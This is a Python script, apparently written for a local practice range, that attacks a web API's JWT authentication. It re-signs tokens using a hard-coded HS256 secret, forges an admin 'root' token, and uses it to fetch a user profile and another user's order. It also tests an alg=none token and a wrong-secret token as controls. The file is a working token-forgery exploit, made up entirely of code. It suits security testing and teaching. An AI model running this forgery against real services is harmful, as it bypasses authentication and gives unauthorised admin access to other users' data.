import urllib.request, json, hmac, hashlib, base64, time
BASE="http://127.0.0.1:8890"
def post(p,obj):
    r=urllib.request.Request(BASE+p,data=json.dumps(obj).encode(),headers={"Content-Type":"application/json"})
    try:
        with urllib.request.urlopen(r,timeout=5) as x: return x.status,x.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
def get(p,tok=None):
    h={}
    if tok: h["Authorization"]="Bearer "+tok
    r=urllib.request.Request(BASE+p,headers=h)
    try:
        with urllib.request.urlopen(r,timeout=5) as x: return x.status,x.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
SECRET=b"range-demo-secret-do-not-reuse"
def sign(payload, header=None):
    header=header or {"alg":"HS256","typ":"JWT"}
    h=b64u(json.dumps(header,separators=(",",":")).encode())
    p=b64u(json.dumps(payload,separators=(",",":")).encode())
    sig=b64u(hmac.new(SECRET,f"{h}.{p}".encode(),hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

print("=== 1) login alice, recompute sig ===")
st,b=post("/api/login",{"username":"alice","password":"alice123"})
print("login",st,b[:300])
tok=json.loads(b).get("token","")
parts=tok.split(".")
h,p,s=parts
pl=json.loads(base64.urlsafe_b64decode(p+"="*(-len(p)%4)))
local=sign(pl)
print("server token:",tok)
print("recomputed  :",local)
print("MATCH:", local==tok)

print("\n=== 2) forge root token (sub=root role=admin tenant=t0) with exp ===")
payload={"sub":"root","role":"admin","tenant":"t0","exp":int(time.time())+3600}
forged=sign(payload)
print("forged:",forged)
st,b=get("/api/user/profile",forged); print("GET /api/user/profile ->",st,b)
st,b=get("/api/orders/3",forged); print("GET /api/orders/3 ->",st,b)

print("\n=== 3) alg=none control ===")
h2=b64u(json.dumps({"alg":"none","typ":"JWT"},separators=(",",":")).encode())
p2=b64u(json.dumps({"sub":"root","role":"admin","tenant":"t0"},separators=(",",":")).encode())
none_tok=f"{h2}.{p2}."
st,b=get("/api/user/profile",none_tok); print("alg=none /api/user/profile ->",st,b)

print("\n=== 4) wrong-secret HS256 control ===")
def sign_wrong(payload):
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p=b64u(json.dumps(payload,separators=(",",":")).encode())
    sig=b64u(hmac.new(b"WRONG",f"{h}.{p}".encode(),hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
st,b=get("/api/user/profile",sign_wrong({"sub":"root","role":"admin","tenant":"t0","exp":int(time.time())+3600}))
print("wrong-secret /api/user/profile ->",st,b)
